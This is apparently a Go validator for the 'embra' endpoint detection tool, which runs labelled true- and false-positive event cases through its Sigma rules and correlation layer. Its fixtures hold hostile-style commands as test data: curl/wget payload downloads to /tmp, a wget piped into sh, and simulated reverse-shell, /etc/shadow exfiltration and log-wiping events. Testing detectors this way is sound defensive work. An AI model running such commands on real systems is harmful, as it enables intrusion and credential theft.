// Command embra-detect-validate runs labeled true-positive and false-positive
// guard cases through the shipped Sigma engine and correlation layer. It is an
// offline detector contract check; no privileged syscall or running agent is
// required.
package main

import (
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"time"

	"embra/internal/correlate"
	"embra/internal/detect"
	"embra/internal/event"
)

type expectation string

const (
	expectPresent expectation = "present"
	expectAbsent  expectation = "absent"
)

type matrixCase struct {
	Name        string
	Layer       string
	Expectation expectation
	Target      string
	Events      []*event.Event
}

type matrixResult struct {
	Name        string      `json:"name"`
	Layer       string      `json:"layer"`
	Expectation expectation `json:"expectation"`
	Target      string      `json:"target"`
	Actual      []string    `json:"actual"`
	Passed      bool        `json:"passed"`
	Reason      string      `json:"reason,omitempty"`
}

type report struct {
	Version       int            `json:"version"`
	Generated     time.Time      `json:"generated_at"`
	RulesPath     string         `json:"rules_path"`
	Rules         int            `json:"rules"`
	Filters       int            `json:"filters"`
	Total         int            `json:"total"`
	Passed        int            `json:"passed"`
	Failed        int            `json:"failed"`
	TPGuards      int            `json:"tp_guards"`
	FPGuards      int            `json:"fp_guards"`
	MatrixResults []matrixResult `json:"results"`
}

func main() {
	rulesPath := flag.String("rules", "configs/sigma", "Sigma ruleset dizini")
	output := flag.String("output", "", "opsiyonel JSON rapor yolu")
	flag.Parse()

	rules, filters, err := detect.LoadDir(*rulesPath)
	if err != nil {
		fmt.Fprintln(os.Stderr, "Sigma ruleset:", err)
		os.Exit(2)
	}
	engine := detect.NewEngine(rules, filters)
	results := runMatrix(engine, detectorMatrix())
	r := report{
		Version: 1, Generated: time.Now(), RulesPath: *rulesPath,
		Rules: engine.Len(), Filters: engine.Filters(), Total: len(results),
		MatrixResults: results,
	}
	for _, result := range results {
		kind := "TP"
		if result.Expectation == expectAbsent {
			kind = "FP"
			r.FPGuards++
		} else {
			r.TPGuards++
		}
		if result.Passed {
			r.Passed++
			fmt.Printf("✓ %-4s %-11s %-28s target=%s\n", kind, result.Layer, result.Name, result.Target)
		} else {
			r.Failed++
			fmt.Printf("✗ %-4s %-11s %-28s %s\n", kind, result.Layer, result.Name, result.Reason)
		}
	}

	encoded, err := json.MarshalIndent(r, "", "  ")
	if err != nil {
		fmt.Fprintln(os.Stderr, "rapor:", err)
		os.Exit(2)
	}
	if *output != "" {
		if err := os.MkdirAll(filepath.Dir(*output), 0o750); err != nil {
			fmt.Fprintln(os.Stderr, "rapor dizini:", err)
			os.Exit(2)
		}
		if err := os.WriteFile(*output, append(encoded, '\n'), 0o600); err != nil {
			fmt.Fprintln(os.Stderr, "rapor yazma:", err)
			os.Exit(2)
		}
		fmt.Println("rapor:", *output)
	}
	if r.Failed > 0 {
		os.Exit(1)
	}
}

func runMatrix(engine *detect.Engine, cases []matrixCase) []matrixResult {
	results := make([]matrixResult, 0, len(cases))
	for _, testCase := range cases {
		actual := evaluateCase(engine, testCase)
		found := contains(actual, testCase.Target)
		passed := found == (testCase.Expectation == expectPresent)
		result := matrixResult{
			Name: testCase.Name, Layer: testCase.Layer, Expectation: testCase.Expectation,
			Target: testCase.Target, Actual: actual, Passed: passed,
		}
		if !passed {
			if testCase.Expectation == expectPresent {
				result.Reason = fmt.Sprintf("beklenen %s görülmedi; actual=%v", testCase.Target, actual)
			} else {
				result.Reason = fmt.Sprintf("yasaklanan %s görüldü; actual=%v", testCase.Target, actual)
			}
		}
		results = append(results, result)
	}
	return results
}

func evaluateCase(engine *detect.Engine, testCase matrixCase) []string {
	seen := map[string]struct{}{}
	switch testCase.Layer {
	case "sigma":
		for _, ev := range testCase.Events {
			for _, finding := range engine.Eval(ev) {
				seen[finding.RuleID] = struct{}{}
			}
		}
	case "correlation":
		correlator := correlate.New(30*time.Second, func(alert *event.Event) {
			if name := alert.Fields["correlation"]; name != "" {
				seen[name] = struct{}{}
			}
		})
		for _, ev := range testCase.Events {
			correlator.Handle(ev)
		}
	}
	actual := make([]string, 0, len(seen))
	for value := range seen {
		actual = append(actual, value)
	}
	sort.Strings(actual)
	return actual
}

func contains(values []string, target string) bool {
	for _, value := range values {
		if value == target {
			return true
		}
	}
	return false
}

func detectorMatrix() []matrixCase {
	return append(sigmaCases(), correlationCases()...)
}

func sigmaCases() []matrixCase {
	const (
		downloadExec = "a2d9e2f3-0f43-4c7a-bcd9-9acfc0d723aa"
		chmodTmp     = "6419afd1-3742-47a5-a7e6-b50386cd15f8"
		wgetTmp      = "cf610c15-ed71-46e1-bdf8-2bd1a99de6c4"
		pipeShell    = "880973f3-9708-491c-a77b-2a35a1921158"
		mkfifo       = "999c3b12-0a8c-40b6-8e13-dd7d62b75c7a"
		tmpShell     = "30bcce26-51c5-49f2-99c8-7b59e3af36c7"
	)
	return []matrixCase{
		{Name: "curl_download_execute", Layer: "sigma", Expectation: expectPresent, Target: downloadExec, Events: []*event.Event{
			execEvent(10, 1, "/usr/bin/sh", "sh -c /usr/bin/curl http://127.0.0.1:9/payload -o /tmp/payload; sh -c true", nil),
		}},
		{Name: "chmod_tmp_payload", Layer: "sigma", Expectation: expectPresent, Target: chmodTmp, Events: []*event.Event{
			execEvent(11, 1, "/usr/bin/chmod", "/usr/bin/chmod +x /tmp/embra-sim/payload.sh", nil),
		}},
		{Name: "wget_tmp_payload", Layer: "sigma", Expectation: expectPresent, Target: wgetTmp, Events: []*event.Event{
			execEvent(12, 1, "/usr/bin/wget", "/usr/bin/wget -q -O /tmp/embra-sim/payload http://127.0.0.1:9/payload", nil),
		}},
		{Name: "wget_pipe_shell", Layer: "sigma", Expectation: expectPresent, Target: pipeShell, Events: []*event.Event{
			execEvent(13, 1, "/usr/bin/bash", "bash -c /usr/bin/wget -qO- http://127.0.0.1:9/payload | sh", nil),
		}},
		{Name: "p10k_worker_fifo", Layer: "sigma", Expectation: expectAbsent, Target: mkfifo, Events: []*event.Event{
			execEvent(20, 1, "/usr/bin/mkfifo", "mkfifo /tmp/p10k.worker.12345.fifo", map[string]string{"parent_binary": "/usr/bin/zsh"}),
		}},
		{Name: "codex_sandbox_wrapper", Layer: "sigma", Expectation: expectAbsent, Target: tmpShell, Events: []*event.Event{
			execEvent(21, 1, "/usr/bin/zsh", `/usr/bin/zsh -c __CODEX_SNAPSHOT_OVERRIDE_SET_0="${CODEX_PERMISSION_PROFILE+x}"; __CODEX_SNAPSHOT_PROXY_OVERRIDE_SET_0="${ALL_PROXY+x}"; GOCACHE=/tmp/embra-go-cache go test ./...`, map[string]string{"parent_binary": "/usr/bin/bwrap"}),
		}},
		{Name: "pacman_install_hook", Layer: "sigma", Expectation: expectAbsent, Target: tmpShell, Events: []*event.Event{
			execEvent(22, 1, "/usr/bin/bash", "/usr/bin/bash -c . /tmp/alpm_0wjX8u/.INSTALL; post_install 4.7.2-1", map[string]string{"parent_binary": "/usr/bin/pacman"}),
		}},
	}
}

func correlationCases() []matrixCase {
	return []matrixCase{
		{Name: "memfd_exec", Layer: "correlation", Expectation: expectPresent, Target: "fileless_exec", Events: []*event.Event{
			baseEvent(event.TypeMemfd, 100, 1, "", map[string]string{"name": "payload"}),
			execEvent(100, 1, "/memfd:payload (deleted)", "/memfd:payload", nil),
		}},
		{Name: "shell_external_connect", Layer: "correlation", Expectation: expectPresent, Target: "revshell", Events: []*event.Event{
			execEvent(110, 1, "/usr/bin/bash", "bash", nil),
			baseEvent(event.TypeNetConnect, 110, 1, "", map[string]string{"dst_ip": "203.0.113.7", "dst_port": "4444"}),
		}},
		{Name: "privesc_then_shell", Layer: "correlation", Expectation: expectPresent, Target: "privesc_shell", Events: []*event.Event{
			withComm(baseEvent(event.TypeSetID, 120, 1, "", map[string]string{"technique": "T1548.001"}), "vuln-svc"),
			execEvent(120, 1, "/bin/sh", "sh", nil),
		}},
		{Name: "bpf_then_log_delete", Layer: "correlation", Expectation: expectPresent, Target: "rootkit_evasion", Events: []*event.Event{
			baseEvent(event.TypeBPF, 130, 1, "", map[string]string{"cmd": "BPF_PROG_LOAD"}),
			baseEvent(event.TypeUnlink, 130, 1, "", map[string]string{"path": "/var/log/auth.log"}),
		}},
		{Name: "mass_delete_then_unlink", Layer: "correlation", Expectation: expectPresent, Target: "data_destruction", Events: []*event.Event{
			baseEvent(event.TypeMassDelete, 140, 1, "/usr/bin/wiper", nil),
			baseEvent(event.TypeUnlink, 140, 1, "/usr/bin/wiper", map[string]string{"path": "/var/log/auth.log"}),
		}},
		{Name: "credential_read_exfil", Layer: "correlation", Expectation: expectPresent, Target: "cred_exfil", Events: []*event.Event{
			baseEvent(event.TypeFileOpen, 150, 1, "", map[string]string{"path": "/etc/shadow", "technique": "T1003.008"}),
			baseEvent(event.TypeNetConnect, 150, 1, "", map[string]string{"dst_ip": "198.51.100.9", "dst_port": "443"}),
		}},
		{Name: "download_then_tmp_exec", Layer: "correlation", Expectation: expectPresent, Target: "download_exec", Events: []*event.Event{
			execEvent(160, 1, "/bin/sh", "sh", nil),
			execEvent(161, 160, "/usr/bin/curl", "curl https://example.invalid/p", nil),
			baseEvent(event.TypeNetConnect, 161, 160, "", map[string]string{"dst_ip": "203.0.113.20", "dst_port": "443"}),
			execEvent(162, 160, "/tmp/payload", "/tmp/payload", nil),
		}},
		{Name: "systemd_proc_fd_exec", Layer: "correlation", Expectation: expectAbsent, Target: "fileless_exec", Events: []*event.Event{
			baseEvent(event.TypeMemfd, 1, 0, "", map[string]string{"name": "sd-executor-state"}),
			execEvent(170, 1, "/proc/self/fd/18", "/proc/self/fd/18", nil),
		}},
		{Name: "shell_loopback_connect", Layer: "correlation", Expectation: expectAbsent, Target: "revshell", Events: []*event.Event{
			execEvent(180, 1, "/usr/bin/zsh", "zsh", nil),
			baseEvent(event.TypeNetConnect, 180, 1, "", map[string]string{"dst_ip": "127.0.0.1", "dst_port": "8080"}),
		}},
		{Name: "browser_spawns_shell", Layer: "correlation", Expectation: expectAbsent, Target: "revshell", Events: []*event.Event{
			execEvent(190, 1, "/usr/lib/firefox/firefox", "firefox", nil),
			baseEvent(event.TypeNetConnect, 190, 1, "", map[string]string{"dst_ip": "198.51.100.10", "dst_port": "443"}),
			execEvent(191, 190, "/bin/sh", "sh", nil),
		}},
		{Name: "sudo_then_shell", Layer: "correlation", Expectation: expectAbsent, Target: "privesc_shell", Events: []*event.Event{
			withComm(baseEvent(event.TypeSetID, 200, 1, "", map[string]string{"technique": "T1548.001"}), "sudo"),
			execEvent(200, 1, "/bin/bash", "bash", nil),
		}},
		{Name: "stealth_delete_different_pid", Layer: "correlation", Expectation: expectAbsent, Target: "rootkit_evasion", Events: []*event.Event{
			baseEvent(event.TypeRawSock, 210, 1, "", nil),
			baseEvent(event.TypeUnlink, 211, 1, "", map[string]string{"path": "/var/log/syslog"}),
		}},
		{Name: "credential_loopback", Layer: "correlation", Expectation: expectAbsent, Target: "cred_exfil", Events: []*event.Event{
			baseEvent(event.TypeFileOpen, 220, 1, "", map[string]string{"path": "/etc/shadow", "technique": "T1003.008"}),
			baseEvent(event.TypeNetConnect, 220, 1, "", map[string]string{"dst_ip": "127.0.0.1", "dst_port": "443"}),
		}},
		{Name: "download_then_system_binary", Layer: "correlation", Expectation: expectAbsent, Target: "download_exec", Events: []*event.Event{
			execEvent(230, 1, "/bin/bash", "bash", nil),
			execEvent(231, 230, "/usr/bin/curl", "curl https://example.invalid/p", nil),
			baseEvent(event.TypeNetConnect, 231, 230, "", map[string]string{"dst_ip": "203.0.113.40", "dst_port": "443"}),
			execEvent(232, 230, "/usr/bin/grep", "grep needle", nil),
		}},
		{Name: "shell_replaced_before_connect", Layer: "correlation", Expectation: expectAbsent, Target: "revshell", Events: []*event.Event{
			execEvent(240, 1, "/usr/bin/sh", "sh", nil),
			execEvent(240, 1, "/usr/bin/node", "node app.js", nil),
			baseEvent(event.TypeNetConnect, 240, 1, "", map[string]string{"dst_ip": "203.0.113.50", "dst_port": "443"}),
		}},
	}
}

func baseEvent(typ string, pid, ppid uint32, binary string, fields map[string]string) *event.Event {
	ev := event.New(event.SourceEmbra, typ)
	ev.PID, ev.PPID, ev.Binary, ev.Fields = pid, ppid, binary, fields
	return ev
}

func execEvent(pid, ppid uint32, binary, command string, fields map[string]string) *event.Event {
	ev := baseEvent(event.TypeProcessExec, pid, ppid, binary, fields)
	ev.Comm = filepath.Base(binary)
	ev.Message = command
	return ev
}

func withComm(ev *event.Event, comm string) *event.Event {
	ev.Comm = comm
	return ev
}
